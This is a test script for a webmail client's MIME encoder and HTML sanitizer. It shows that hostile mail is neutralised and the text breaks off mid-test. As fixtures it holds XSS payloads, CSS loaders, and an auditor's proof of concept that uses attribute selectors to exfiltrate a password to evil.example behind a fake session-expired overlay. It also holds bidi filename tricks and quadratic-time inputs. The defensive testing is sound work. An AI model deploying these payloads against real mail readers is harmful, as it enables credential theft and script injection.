// Checks of the browser's mail code that need no browser (docs/E2EE.md,
// stage B): src/crypto/mime.ts round-trips through postal-mime, and
// src/crypto/sanitize.ts holds against hostile HTML (DOMPurify on jsdom).
// Node runs the TypeScript sources directly (type stripping, Node ≥ 23.6).
//
//   node scripts/mail-check.mjs

import assert from "node:assert/strict";
import { JSDOM } from "jsdom";
import createDOMPurify from "dompurify";
import PostalMime from "postal-mime";
import { buildMime, buildMimeBytes, encodeWords, quotedPrintable } from "../src/crypto/mime.ts";
import { cleanCss, flattenDeepHtml, MAX_HTML_DEPTH, quoteCss, roughText, sanitizeMailHtml, SanitizeTimeout, sanitizeQuoteHtml, stripTracking, withRemoteImages } from "../src/crypto/sanitize.ts";
import { linkLabel, stripBidi, stripBidiOverrides } from "../src/features/mail/linklabel.ts";
import { readFileSync } from "node:fs";
import { blobType } from "../src/features/mail/attachtype.ts";
import { declaredWidth, fitCss, MIN_FIT_SCALE } from "../src/features/mail/fitwidth.ts";
import { fromLocalInput, laterPresets, laterProblem, toLocalInput } from "../src/features/mail/later.ts";
import { composeHref, parsePrefill } from "../src/features/mail/prefill.ts";
import { firstInternational, isInternational } from "../src/features/mail/eai.ts";
import { baseAddress, defaultFrom, lostAlias, pickIdentity, reachedAlias, revealsAlias, withoutAddress } from "../src/features/mail/fromIdentity.ts";
import { HOME_PATH, nextPath } from "../src/api/nextPath.ts";
import { checkPassword } from "../src/lib/passwordPolicy.ts";
import { payOriginOf } from "../src/features/pricing/payOrigin.ts";
import { CLEARNET_FALLBACK, clearnetHost, clearnetHref } from "../src/features/legal/clearnetHref.ts";
import { hashId, scrollToWhenPresent } from "../src/features/legal/hashTarget.ts";
import { swAction } from "../src/api/swPolicy.ts";
import { MINIMUM_AGE, TERMS_SECTIONS, TERMS_VERSION, TKG_NOTICE } from "../src/features/legal/terms.ts";
import { FORM_FIELDS, signupFailure } from "../src/features/auth/signupFailure.ts";

let failed = 0;
async function check(name, fn) {
  try {
    await fn();
    console.log("ok  ", name);
  } catch (e) {
    failed++;
    console.log("FAIL", name);
    console.log("     ", e instanceof Error ? e.message : e);
  }
}

// ── mime.ts ────────────────────────────────────────────────────────────────

const bytes = n => Uint8Array.from({ length: n }, (_, i) => (i * 37 + 11) & 0xff);
const longLine = "Grüße aus Köln – ".repeat(12) + "Ende";
const message = {
  from: { name: "Jörg Müller", email: "joerg@example.test" },
  to: [{ name: "Smith, Anna", email: "anna@example.test" }, { email: "bob@example.test" }],
  cc: [{ name: "日本語の名前", email: "jp@example.test" }],
  bcc: [{ email: "hidden@example.test" }],
  subject: "Angebot für Größe XL – sehr langer Betreff mit Umlauten äöü und Emoji 🎉 der umgebrochen werden muss",
  date: new Date(Date.UTC(2026, 10, 26, 9, 5, 7)),
  messageId: "abc123@example.test",
  inReplyTo: "parent@example.test",
  references: ["root@example.test", "parent@example.test"],
  text: `Hallo Anna,\n\n${longLine}\n.\nFrom here on\nTrailing space \nTab\tinside\n= sign`,
  html: `<p>Hallo <b>Anna</b> 🎉</p><p>${longLine}</p><img src="cid:logo@x">`,
  attachments: [
    { filename: "Rechnung März.pdf", contentType: "application/pdf", data: bytes(5000) },
    { filename: "plain.txt", contentType: "text/plain", data: new TextEncoder().encode("plain\r\nfile") },
    { filename: "logo.png", contentType: "image/png", data: bytes(300), contentId: "logo@x", inline: true },
  ],
  headers: { "X-Uplance-Ref": "reply=12; forward=0" },
};

await check("mime: every line ends in CRLF and is at most 998 (headers 78) characters", () => {
  const raw = buildMime(message);
  assert.ok(!/[^\r]\n/.test(raw) && !/\r(?!\n)/.test(raw), "bare LF or CR");
  assert.ok(/^[\x00-\x7f]*$/.test(raw), "not 7-bit");
  const [head, body] = raw.split("\r\n\r\n", 2);
  for (const l of head.split("\r\n")) assert.ok(l.length <= 78, `header line too long: ${l}`);
  for (const l of body.split("\r\n")) assert.ok(l.length <= 998, "body line too long");
});

await check("mime: round trip through postal-mime", async () => {
  const e = await PostalMime.parse(buildMimeBytes(message), { attachmentEncoding: "arraybuffer" });
  assert.equal(e.subject, message.subject);
  assert.equal(e.from.name, "Jörg Müller");
  assert.equal(e.from.address, "joerg@example.test");
  assert.deepEqual(e.to.map(a => [a.name, a.address]), [["Smith, Anna", "anna@example.test"], ["", "bob@example.test"]]);
  assert.equal(e.cc[0].name, "日本語の名前");
  assert.equal(e.bcc[0].address, "hidden@example.test");
  assert.equal(e.messageId, "<abc123@example.test>");
  assert.equal(e.inReplyTo, "<parent@example.test>");
  assert.equal(e.references, "<root@example.test> <parent@example.test>");
  assert.equal(new Date(e.date).getTime(), message.date.getTime());
  assert.equal(e.text.replace(/\r\n/g, "\n").trimEnd(), message.text);
  assert.ok(e.html.includes(longLine) && e.html.includes("🎉"), "html");
  assert.equal(e.attachments.length, 3);
  const byName = n => e.attachments.find(a => a.filename === n);
  const [pdf, txt, logo] = [byName("Rechnung März.pdf"), byName("plain.txt"), byName("logo.png")];
  assert.equal(pdf.mimeType, "application/pdf");
  assert.deepEqual(new Uint8Array(pdf.content), message.attachments[0].data);
  assert.deepEqual(new Uint8Array(txt.content), message.attachments[1].data);
  assert.equal(logo.contentId, "<logo@x>");
  assert.equal(logo.related, true);
  assert.deepEqual(new Uint8Array(logo.content), message.attachments[2].data);
  assert.equal(e.headers.find(h => h.key === "x-uplance-ref")?.value, "reply=12; forward=0");
});

await check("mime: plain text only, no attachments", async () => {
  const raw = buildMime({ from: { email: "a@example.test" }, to: [{ email: "b@example.test" }], subject: "Hi", text: "one\ntwo" });
  assert.ok(raw.includes("Content-Type: text/plain; charset=utf-8") && !raw.includes("multipart"));
  const e = await PostalMime.parse(raw);
  assert.equal(e.text.replace(/\r\n/g, "\n").trimEnd(), "one\ntwo");
});

await check("mime: RFC 2047 words stay short and never split a character", () => {
  for (const w of encodeWords("ä".repeat(100) + "🎉".repeat(30)).split(" ")) {
    assert.ok(w.length <= 75, w);
    const b = Buffer.from(w.slice(10, -2), "base64");
    assert.equal(Buffer.from(b.toString("utf8"), "utf8").length, b.length, "split character");
  }
  assert.equal(encodeWords("plain ascii"), "plain ascii");
  assert.ok(encodeWords("=?looks encoded?=").startsWith("=?UTF-8?B?"));
});

await check("mime: quoted-printable soft breaks and trailing spaces", () => {
  const qp = quotedPrintable("x".repeat(200) + "\nend \n.");
  for (const l of qp.split("\r\n")) assert.ok(l.length <= 76);
  assert.ok(qp.includes("end=20\r\n") && qp.includes("=2E"));
});

// ── sanitize.ts ────────────────────────────────────────────────────────────

const purify = createDOMPurify(new JSDOM("").window);
const clean = (html, opts = {}) => sanitizeMailHtml(html, opts, purify);

const hostile = [
  ["script", `<p>a</p><script>alert(1)</script>`, /<script|alert/i],
  ["event handlers", `<img src="cid:x" onerror="alert(1)"><p onclick="x()" onmouseover="y()">t</p><body onload="z()">`, /\bon\w+=/i],
  ["javascript: links", `<a href="javascript:alert(1)">x</a><a href=" JaVaScRiPt:alert(1)">y</a><a href="vbscript:x">z</a>`, /script:/i],
  ["data: html links", `<a href="data:text/html;base64,PHNjcmlwdD4=">x</a>`, /data:text/i],
  ["iframe, object, embed", `<iframe src="https://evil.test"></iframe><object data="x"></object><embed src="y">`, /<(iframe|object|embed)/i],
  ["forms", `<form action="https://evil.test"><input name="pw"><button>go</button><textarea></textarea></form>`, /<(form|input|button|textarea)/i],
  ["svg and math", `<svg><script>alert(1)</script><a xlink:href="javascript:x"/></svg><math><mi xlink:href="javascript:x">`, /<(svg|math)|javascript/i],
  ["meta refresh, base, link", `<meta http-equiv="refresh" content="0;url=https://evil.test"><base href="https://evil.test/"><link rel="stylesheet" href="https://evil.test/x.css">`, /<(meta|base|link)/i],
  ["@import and url() in style", `<style>@import url("https://evil.test/a.css"); body { background: url(https://evil.test/t.gif) }</style><p style="background-image:url('https://evil.test/p.gif')">x</p>`, /@import|evil\.test/i],
  ["css expression and positioning", `<p style="width: expression(alert(1)); position: fixed; top:0">x</p>`, /expression\(|position/i],
  ["mutation XSS", `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`, /onerror/i],
  ["srcset", `<img src="cid:a" srcset="https://evil.test/a.png 2x">`, /srcset|evil/i],
  ["template", `<template><img src=x onerror=alert(1)></template>`, /onerror/i],
];
for (const [name, html, bad] of hostile) {
  await check(`sanitize: ${name}`, () => {
    const out = clean(html).html;
    assert.ok(!bad.test(out), out);
  });
}

await check("sanitize: remote images held back as placeholders that name their index", () => {
  const html = `<p>x</p><img src="https://images.test/banner.png" width="600" alt="Banner">`;
  const blocked = clean(html);
  assert.equal(blocked.blockedImages, 1);
  assert.ok(!/images\.test|src=|proxy/.test(blocked.html), blocked.html);
  assert.ok(blocked.html.includes('data-remote="0"'), blocked.html);
  assert.deepEqual(blocked.remoteUrls, ["https://images.test/banner.png"]);
  // There is no option that puts a remote or proxy URL into the frame.
  const again = clean(html, { remote: true, proxy: () => "/api/proxy/image?u=x&uid=1&e=1&s=x" });
  assert.ok(!/src=|images\.test|proxy/.test(again.html), again.html);
});

const parser = new (new JSDOM("").window.DOMParser)();

await check("sanitize: allowed images go in as the data: URLs the page loaded", () => {
  const html = [
    `<img src="https://images.test/a.png" alt="a">`,
    `<img src=" https://images.test/b.png ">`,
    `<img src="https://images.test/a.png" alt="a again">`,
    `<img src="https://images.test/refused.png">`,
    `<img src="https://news.test/open.gif" width="1" height="1">`,
    `<img src="javascript:alert(1)">`,
    `<p>data-remote="0"</p>`,
  ].join("");
  const first = clean(html);
  // Only real remote images are collected (each once), trackers and bad schemes never.
  assert.deepEqual(first.remoteUrls, ["https://images.test/a.png", "https://images.test/b.png", "https://images.test/refused.png"]);
  assert.equal(first.blockedImages, 4);
  const png = "data:image/png;base64,iVBORw0KGgo=";
  const loaded = new Map([[first.remoteUrls[0], png], [first.remoteUrls[1], png + "QQ=="], [first.remoteUrls[2], "https://evil.test/x.png"]]);
  const shown = withRemoteImages(first.html, first.remoteUrls, u => loaded.get(u), parser);
  const srcs = [...shown.matchAll(/src="([^"]*)"/g)].map(m => m[1]);
  assert.deepEqual(srcs, [png, png + "QQ==", png], shown);
  // Not a data: image (or not loaded): stays a placeholder; text is untouched.
  assert.equal((shown.match(/<img data-remote="/g) ?? []).length, 1, shown);
  assert.ok(!/refused|evil|news\.test|javascript/.test(shown), shown);
  assert.ok(shown.includes("<p>data-remote=\"0\"</p>"), shown);
  // Style sheets keep their place (body context), nothing else changes.
  const withSheet = clean(`<style>p{color:red}</style><img src="https://images.test/a.png">`);
  const out = withRemoteImages(withSheet.html, withSheet.remoteUrls, () => png, parser);
  assert.ok(out.startsWith("<style>p{color:red}</style>") && out.includes(`src="${png}"`), out);
});

await check("sanitize: the message frame's own CSP allows data: images only", () => {
  // util.ts imports the app's i18n, so its source is checked here.
  const src = readFileSync(new URL("../src/features/mail/util.ts", import.meta.url), "utf8");
  const fn = src.slice(src.indexOf("export function frameDocument"));
  const head = fn.slice(0, fn.indexOf("${html}"));
  assert.ok(head.includes(`<meta http-equiv="Content-Security-Policy" content="default-src 'none'; img-src data:; style-src 'unsafe-inline'">`), head);
});

await check("frame: fixed-width mail is zoomed to fit, fluid and responsive mail is not", () => {
  // A table in a cell keeps its width; a top-level table, cells and images shrink.
  assert.equal(declaredWidth(`<table width="100%"><tr><td align="center"><table width="560"><tr><td width="280">a</td></tr></table></td></tr></table>`), 560);
  assert.equal(declaredWidth(`<table width="560"><tr><td width="280">a</td></tr></table>`), 0);
  assert.equal(declaredWidth(`<table><tr><td>a</td></tr></table><table width="600"><tr><td>b</td></tr></table>`), 0);
  assert.equal(declaredWidth(`<div style="width: 600px">a</div><img width="900" src="data:,">`), 600);
  assert.equal(declaredWidth(`<table><tr><td style="min-width:640px;width:100%">a</td></tr></table>`), 640);
  assert.equal(declaredWidth(`<style>.wrap{width:620px}</style><div class="wrap">a</div>`), 620);
  // Fluid (percent width or max-width) and plain text: nothing to fit.
  assert.equal(declaredWidth(`<table width="600" style="width:100%;max-width:600px"><tr><td>a</td></tr></table>`), 0);
  assert.equal(declaredWidth(`<table width="100%"><tr><td>a</td></tr></table><p>hi</p>`), 0);
  assert.equal(fitCss(`<p>hello</p>`), "");
  // A mail with its own width media queries adapts itself.
  assert.equal(declaredWidth(`<style>@media only screen and (max-width:600px){.w{width:100%!important}}</style><div style="width:600px"></div>`), 0);
  assert.equal(declaredWidth(`<style>@media (prefers-color-scheme: dark){p{color:#fff}}</style><div style="width:600px"></div>`), 600);
  assert.equal(declaredWidth(`<div style="width:99999px">a</div>`), 1600);
  // Every frame width below what the mail needs gets a zoom that fits it, down to the floor.
  const css = fitCss(`<div style="width:560px"></div>`);
  const need = 560 + 32 + 16;
  const rules = [...css.matchAll(/max-width:(\d+)px\){:root{zoom:([\d.]+)}/g)].map(m => [Number(m[1]), Number(m[2])]);
  assert.ok(rules.length > 10 && !/[<>"']/.test(css), css);
  for (let v = 300; v < need; v++) {
    const active = rules.filter(([x]) => v <= x).pop();
    assert.ok(active, `no rule at ${v}`);
    const [, zoom] = active;
    assert.ok(zoom >= MIN_FIT_SCALE && zoom < 1, `zoom ${zoom} at ${v}`);
    if (zoom > MIN_FIT_SCALE) assert.ok(need * zoom <= v, `overflow at ${v}: ${need * zoom}`);
    if (v > need * MIN_FIT_SCALE + 8) assert.ok(need * zoom > v - 9, `zoomed too far at ${v}: ${need * zoom}`);
  }
  assert.ok(!rules.some(([x]) => x >= need), "a frame that is wide enough is left alone");
});

await check("sanitize: 300 images stay quick and index at most 500 URLs", () => {
  const many = Array.from({ length: 700 }, (_, i) => `<img src="https://images.test/${i}.png">`).join("");
  const t0 = performance.now();
  const out = clean(many);
  assert.equal(out.remoteUrls.length, 500);
  assert.equal(out.blockedImages, 700);
  assert.equal((out.html.match(/data-remote="x"/g) ?? []).length, 200);
  assert.ok(performance.now() - t0 < 5000, "too slow");
});

await check("sanitize: tracking pixels dropped, even when images are allowed", () => {
  const html = [
    `<img src="https://news.test/open.gif" width="1" height="1">`,
    `<img src="https://news.test/x.gif" style="display:none">`,
    `<img src="https://news.test/y.gif" style="width:0px;height:0px">`,
    `<img src="https://www.google-analytics.com/collect?v=1">`,
    `<img src="https://sub.mailtrack.io/trace/123">`,
    `<img src="https://shop.test/track/open/abc">`,
    `<img src="https://www.facebook.com/tr?id=1">`,
  ].join("");
  const out = clean(html);
  assert.ok(!/<img/i.test(out.html), out.html);
  assert.equal(out.blockedImages, 0);
  assert.deepEqual(out.remoteUrls, []);
});

await check("sanitize: tracking parameters stripped, links open safely", () => {
  const out = clean(`<a href="https://shop.test/p?utm_source=n&amp;id=7&amp;fbclid=x&amp;gclid=y&amp;mc_eid=1&amp;mc_cid=2&amp;_hsenc=3&amp;_hsmi=4&amp;yclid=5&amp;igshid=6&amp;ref_src=7#top">x</a><a href="mailto:a@example.test">m</a>`).html;
  assert.ok(out.includes('href="https://shop.test/p?id=7#top"'), out);
  assert.equal((out.match(/target="_blank"/g) ?? []).length, 2, out);
  assert.equal((out.match(/rel="noopener noreferrer"/g) ?? []).length, 2, out);
  assert.equal(stripTracking("https://x.test/?utm_medium=a"), "https://x.test/");
  assert.equal(stripTracking("mailto:a@b?utm_x=1"), "mailto:a@b?utm_x=1");
});

await check("sanitize: cid: references resolve to the message's own parts", () => {
  const png = "data:image/png;base64,iVBORw0KGgo=";
  const out = clean(`<img src="cid:Logo@X"><img src="cid:missing@x">`, { cid: id => (id === "logo@x" ? png : undefined) }).html;
  assert.ok(out.includes(`src="${png}"`), out);
  assert.equal((out.match(/src=/g) ?? []).length, 1, out);
});

await check("sanitize: ordinary mail survives", () => {
  const html = `<table width="600" cellpadding="4"><tr><td bgcolor="#eee" style="color: #333; font-size: 14px">Hallo <b>Welt</b></td></tr></table><blockquote>zitiert</blockquote>`;
  const out = clean(html).html;
  for (const s of ["<table", 'cellpadding="4"', 'bgcolor="#eee"', "color: #333", "<b>Welt</b>", "<blockquote>"]) assert.ok(out.includes(s), `${s} missing: ${out}`);
});

// CSS that loads something without url(): image-set() and friends (the
// auditor's poc_css). Nothing may survive that names a resource.
const loaders = {
  "image-set in a style attribute": `<div style='background-image:image-set("/api/proxy/image?u=ATTR&uid=7&e=1&s=x" 1x);width:50px;height:50px'>a</div>`,
  "-webkit-image-set in a sheet": `<style>p{background:-webkit-image-set("/track-sheet" 1x)}</style><p>b</p>`,
  "image-set to a remote host": `<div style='background-image:image-set("http://127.0.0.1:47312/remote" 1x)'>c</div>`,
  "@import with a string": `<style>@import "/import-test";@import'/b';</style>x`,
  ":has() exfiltration": `<style>body:has(a[href^="https://x"]) p{background:image-set("/has-test" 1x)}</style><a href="https://x/y">l</a><p>q</p>`,
  "cross-fade, element, paint, src, image": `<style>a{background-image:cross-fade(url(/a), "/b" 50%)} b{background:-moz-element(#x)} i{mask-image:paint(x)} u{background-image:src("/c")} s{list-style-image:image("/d")}</style><p style="cursor:image-set('/e' 1x),auto;border-image-source:-webkit-cross-fade('/f','/g',50%)">x</p>`,
  "@font-face and strings in image properties": `<style>@font-face{font-family:x;src:local(a),"/font"} p{list-style:"/h"} q{content:"/i"} r{mask:"/j"} t{shape-outside:"/k"} v{filter:"/l"}</style>y`,
  "escapes and comments": `<style>p{background:im\\61ge-set("/m" 1x)} q{background:image/**/-set("/n" 1x)} r{background:URL( "/o" )}</style>z`,
};
for (const [name, html] of Object.entries(loaders)) {
  await check(`sanitize: ${name} neutralised`, () => {
    const out = clean(html).html.replaceAll("&quot;", '"');
    assert.ok(!/(image-set|cross-fade|element|paint|src|image|url)\s*\(|@import|@font-face/i.test(out), out);
    // Strings with a path only in attribute selectors and links, which load nothing.
    assert.ok(!/["'][^"']*\/[^"']*["']/.test(out.replace(/<a [^>]*>|\[[^\]]*\]/g, "")), `a path survives: ${out}`);
  });
}

await check("sanitize: cleanCss keeps what newsletters need", () => {
  const sheet = cleanCss(`.c:after{content:"";display:table;clear:both} @media (max-width:600px){.w{width:100%!important}} td{background:#f60 url(x) no-repeat center/cover;font-family:"Helvetica Neue",Arial}`, true);
  for (const s of ['content:""', "display:table", "@media (max-width:600px)", "width:100%!important", 'font-family:"Helvetica Neue",Arial', "background:#f60 none no-repeat center/cover"]) {
    assert.ok(sheet.includes(s), `${s} missing: ${sheet}`);
  }
});

// A typical newsletter (table layout, a style sheet with classes and media
// queries, inline styles, a hero image, a button) still renders reasonably.
const newsletter = `<!doctype html><html><head><style type="text/css">
body{margin:0;padding:0;background-color:#f4f4f4;font-family:"Helvetica Neue",Helvetica,Arial,sans-serif}
.wrapper{width:100%;table-layout:fixed}
.main{background-color:#ffffff;margin:0 auto;width:100%;max-width:600px;border-spacing:0}
.button a{background:#0057ff;color:#ffffff !important;text-decoration:none;padding:12px 24px;border-radius:4px;display:inline-block}
.hero{background-image:url("https://cdn.news.test/bg.jpg");background-size:cover}
@media screen and (max-width:600px){.column{width:100% !important;display:block !important}.h1{font-size:24px !important}}
</style></head><body>
<center class="wrapper"><table class="main" width="600" cellpadding="0" cellspacing="0" role="presentation">
<tr><td class="hero" style="padding:40px 20px;text-align:center;background-color:#222"><h1 class="h1" style="color:#fff;font-size:32px;margin:0">Herbst-Sale</h1></td></tr>
<tr><td><img src="https://cdn.news.test/hero.jpg" width="600" alt="Herbst" style="display:block;max-width:100%;height:auto"></td></tr>
<tr><td class="column" style="padding:20px;font-size:16px;line-height:24px;color:#333">Bis zu <strong>50 %</strong> auf alles.</td></tr>
<tr><td class="button" align="center" style="padding:20px"><a href="https://shop.news.test/sale?utm_source=nl&amp;id=9">Jetzt shoppen</a></td></tr>
<tr><td style="font-size:12px;color:#999;padding:20px;text-align:center"><a href="https://news.test/unsubscribe">Abmelden</a></td></tr>
</table></center></body></html>`;

await check("sanitize: a newsletter still renders reasonably in the reader", () => {
  const out = clean(newsletter).html;
  for (const s of ["<style", ".main{background-color:#ffffff", "@media screen and (max-width:600px)", "width:100% !important", 'class="main"', 'class="button"',
    'width="600"', "padding:40px 20px", "line-height:24px", "<strong>50 %</strong>", 'href="https://shop.news.test/sale?id=9"', "Abmelden", 'data-remote="0"']) {
    assert.ok(out.includes(s), `${s} missing: ${out}`);
  }
  assert.ok(!/cdn\.news\.test/.test(out), out);
});

await check("sanitize: HTML nested 50,000 deep is flattened beyond 100 levels, quickly, its text kept", () => {
  const depth = html => {
    let d = 0, max = 0;
    for (const m of html.matchAll(/<(\/?)(div|span|b)\b[^>]*>/g)) max = Math.max(max, (d += m[1] ? -1 : 1));
    return max;
  };
  for (const nl of ["", "\r\n"]) {
    const deep = ("<div>" + nl).repeat(50000) + "deep text" + ("</div>" + nl).repeat(50000);
    const flat = flattenDeepHtml(deep);
    assert.ok(depth(flat) <= MAX_HTML_DEPTH, `depth ${depth(flat)}`);
    assert.ok(flat.includes("deep text"));
    const t0 = performance.now();
    const out = clean(deep).html;
    const ms = performance.now() - t0;
    assert.ok(out.includes("deep text") && depth(out) <= MAX_HTML_DEPTH, out.slice(0, 200));
    assert.ok(ms < 3000, `sanitized in ${ms.toFixed(0)} ms`);
  }
  // Ordinary mail is left as it was; tags beyond the cap go, their content stays.
  assert.equal(flattenDeepHtml("<p>a <b>b</b></p>"), "<p>a <b>b</b></p>");
  const mixed = "<div>".repeat(150) + "<style>p{color:red}</style><b>x</b><img src=x>" + "</div>".repeat(150) + "<p>after</p>";
  const f = flattenDeepHtml(mixed);
  assert.ok(f.includes("x<img src=x>") && f.endsWith("<p>after</p>") && !f.includes("<style>"), f.slice(-200));
  assert.ok(sanitizeQuoteHtml(("<div>").repeat(5000) + "q" + "</div>".repeat(5000), {}, purify).includes("q"));
});

// The audit's freezes: crafted mail that made these functions quadratic
// (18 s for 240 kB of "<a '" behind 101 divs, 77 s for one long CSS word).
// Each must take well under a second on 2 MB.
await check("sanitize: crafted HTML and CSS take linear time (no frozen tab)", () => {
  const MB2 = 2 << 20;
  const fill = (unit, prefix = "") => prefix + unit.repeat(Math.floor((MB2 - prefix.length) / unit.length));
  const deep = "<div>".repeat(101);
  const cases = [
    ["flatten: unclosed quotes", () => flattenDeepHtml(fill("<a '", deep))],
    ["flatten: unclosed attribute value", () => flattenDeepHtml(fill('<a b="', deep))],
    ["flatten: raw-text elements", () => flattenDeepHtml(fill("<style>x</style>", deep))],
    ["flatten: raw-text element never closed", () => flattenDeepHtml(fill("<title>", deep))],
    ["flatten: comments", () => flattenDeepHtml(fill("<!--", deep))],
    ["cleanCss: @font-face{", () => cleanCss(fill("@font-face{"), true)],
    ["cleanCss: url(", () => cleanCss(fill("url("), true)],
    ["cleanCss: /*", () => cleanCss(fill("/*"), true)],
    ["cleanCss: one long word", () => cleanCss(fill("a"), true)],
    ["cleanCss: long word in an attribute", () => cleanCss(fill("a"), false)],
    ["quoteCss: /*", () => quoteCss(fill("/*"))],
    ["roughText: <head ", () => roughText(fill("<head "))],
    ["roughText: <", () => roughText(fill("<"))],
    ["roughText: <br", () => roughText(fill("<br"))],
    ["roughText: spaces", () => roughText(fill(" "))],
  ];
  for (const [name, fn] of cases) {
    const t0 = performance.now();
    fn();
    const ms = performance.now() - t0;
    assert.ok(ms < 1000, `${name}: ${ms.toFixed(0)} ms`);
  }
});

await check("sanitize: the linear rewrites keep the old results", () => {
  // flattenDeepHtml: tags in quoted values and raw text are not tags; a tag
  // that never ends takes the rest of the document (as in the browser).
  const deep = "<div>".repeat(MAX_HTML_DEPTH);
  assert.equal(flattenDeepHtml(deep + '<b title="a > <i>">x</b><style>p>a{}</STYLE><i>y</i>'), deep + "xy");
  assert.equal(flattenDeepHtml(deep + "<b>x</b><i title='a"), deep + "x<i title='a");
  // A quote inside an unquoted value is a character (it used to hide the tags after it).
  assert.equal(flattenDeepHtml(deep + "<b alt=it's>x</b>"), deep + "x");
  // <div/> opens a div that stays open (only void elements close themselves).
  assert.equal(flattenDeepHtml("<div/>".repeat(300) + "<br/>t"), "<div/>".repeat(MAX_HTML_DEPTH) + "<br/>t");
  // cleanCss and quoteCss: comments, @font-face, url() and every loading function.
  assert.equal(cleanCss("a{b:URL ( x );c:-webkit-Image-Set(y)} /* z */ @Font-Face {src:q} d{e:f}", true), "a{b:none; c:x-blocked(y)}   d{e:f}");
  assert.equal(cleanCss("color:red; background: xurl(a) url(b", false), "color:red; background: xnone x-blocked(b");
  assert.equal(cleanCss("a{b:c} /* open", true), "a{b:c} /* open");
  assert.equal(quoteCss("color:/* x */red;margin:0"), "color: red; margin: 0");
  // roughText: head, style and script go, block ends become line breaks.
  assert.equal(roughText("<HEAD><title>t</title></head ><p>a &amp; b</p>  \n<br/>c<style>x</STYLE>&lt;d&gt;<header>e</header>"), "a & b\n\nc <d>e");
  assert.equal(roughText("a <b"), "a <b");
});

await check("sanitize: past its time budget sanitizing stops (the reader shows text)", () => {
  const big = "<p style='color:red'>x</p>".repeat(20000);
  assert.throws(() => sanitizeMailHtml(big, { budgetMs: 1 }, purify), SanitizeTimeout);
  // The instance still works afterwards, its hooks gone.
  const r = sanitizeMailHtml("<p onclick=x>hi<img src=https://a.test/x.png></p>", {}, purify);
  assert.equal(r.html, '<p>hi<img data-remote="0"></p>');
  assert.equal(purify.sanitize("<p style='background:url(x)'>a</p>"), "<p style=\"background:url(x)\">a</p>");
  assert.ok(sanitizeMailHtml("<p>ok</p>", { budgetMs: 60000 }, purify).html === "<p>ok</p>");
  const reader = readFileSync(new URL("../src/features/mail/clientmsg.ts", import.meta.url), "utf8");
  assert.ok(/budgetMs: full \? undefined : SANITIZE_BUDGET_MS/.test(reader) && /instanceof SanitizeTimeout\) return simplifiedView\(d, c, "slow"\)/.test(reader));
});

await check("sanitize: quoting and the protected message page have a time budget too (text instead)", () => {
  const big = "<p style='color:red'>x</p>".repeat(20000);
  assert.throws(() => sanitizeQuoteHtml(big, { budgetMs: 1 }, purify), SanitizeTimeout);
  // The instance still works afterwards, its hooks gone; within the budget nothing changes.
  assert.equal(sanitizeQuoteHtml("<p class=x onclick=y>hi</p>", {}, purify), "<p>hi</p>");
  assert.equal(sanitizeQuoteHtml("<p class=x onclick=y>hi</p>", { budgetMs: 60000 }, purify), "<p>hi</p>");
  assert.equal(purify.sanitize("<p class=x>a</p>"), "<p class=\"x\">a</p>");
  const compose = readFileSync(new URL("../src/features/mail/composeInit.ts", import.meta.url), "utf8");
  assert.ok(/sanitizeQuoteHtml\(html, \{ budgetMs: SANITIZE_BUDGET_MS \}\)/.test(compose) && /instanceof SanitizeTimeout\) return textToHtml\(/.test(compose));
  const secure = readFileSync(new URL("../src/features/secure/SecurePage.tsx", import.meta.url), "utf8");
  assert.ok(/budgetMs: SANITIZE_BUDGET_MS/.test(secure) && /instanceof SanitizeTimeout\)\) throw e/.test(secure) && /simplified: true/.test(secure));
});

await check("reader: link texts and file names without bidi controls; look-alike hosts named", () => {
  assert.equal(stripBidi("invoice‮gpj.exe⁦x⁩‏؜"), "invoicegpj.exex");
  const label = u => linkLabel(u, new URL(u).href);
  assert.equal(label("https://example.com/a?b#c"), "https://example.com/a?b#c");
  assert.equal(label("https://Example.COM:8080/x"), "https://Example.COM:8080/x");
  assert.equal(label("https://аpple.com/login"), "https://аpple.com/login (xn--pple-43d.com)");
  assert.equal(label("https://apple.com@evil.test/"), "https://apple.com@evil.test/ (evil.test)");
  assert.equal(label("https://x.test/‮gpj.exe"), "https://x.test/gpj.exe");
  const reader = readFileSync(new URL("../src/features/mail/Reader.tsx", import.meta.url), "utf8");
  assert.ok(!reader.includes("message/rfc822"), "the .eml blob downloads as application/octet-stream");
  assert.ok(reader.includes("stripBidi(a.filename"));
});

await check("reader and list: plain text, subjects, previews and names without bidi overrides; RTL text kept", () => {
  assert.equal(stripBidiOverrides("https://pay‮gnp.evil.example/‬invoice"), "https://paygnp.evil.example/invoice");
  assert.equal(stripBidiOverrides("a‪b‫c‭d⁦e⁧f⁨g⁩h"), "abcdefgh");
  // Arabic and Hebrew need no control to show; the marks LRM, RLM, ALM stay.
  const rtl = "مرحبا שלום 123 ‎‏؜";
  assert.equal(stripBidiOverrides(rtl), rtl);
  const src = f => readFileSync(new URL(`../src/features/mail/${f}`, import.meta.url), "utf8");
  assert.ok(/const text = stripBidiOverrides\(raw\)/.test(src("LinkedText.tsx")), "plain-text bodies");
  const list = src("MessageList.tsx");
  assert.ok(list.includes("stripBidiOverrides(m.preview)") && list.includes("stripBidiOverrides(m.subject)"), "list preview and subject");
  const reader = src("Reader.tsx");
  assert.ok(reader.includes("stripBidiOverrides(detail.subject)") && reader.includes("stripBidiOverrides(m.preview)"), "reader subject and preview");
  const util = src("util.ts");
  assert.ok(/addressName[\s\S]*?stripBidiOverrides\(a\.name/.test(util) && /formatAddress[\s\S]*?stripBidiOverrides\(a\.name/.test(util), "display names");
});

// The quote profile: HTML that lands in the app's own document (the reply
// editor, signatures, paste). The auditor's poc_reply: a received mail's
// <style> restyled the whole app and read the password field's value
// through attribute selectors and image requests carrying the cookie.
const quote = html => sanitizeQuoteHtml(html, {}, purify);

await check("quote: <style>, class and id stripped (poc_reply)", () => {
  const mail = `<p>hi</p><style>
input[value^="h"]{background-image:image-set("/api/proxy/image?u=https%3A%2F%2Fevil.example%2Fpw-starts-h" 1x)}
body::after{content:"Session expired - reply with your password";position:absolute;top:0;left:0;width:100%;height:100%;background:#fff;font-size:30px;z-index:99999}
</style><p class="mc-compose" id="pw">x</p>`;
  const out = quote(clean(mail).html);
  assert.ok(!/<style|class=|id=|image-set|Session expired|proxy/i.test(out), out);
  assert.ok(out.includes("<p>hi</p>") && out.includes("<p>x</p>"), out);
});

await check("quote: inline styles only from the short list, with plain values", () => {
  const out = quote(`<p style="color:#c00;background-color:rgb(1,2,3);font-weight:bold;text-align:center;padding:4px 8px;border:1px solid #ccc;margin:0 0 8px">a</p>` +
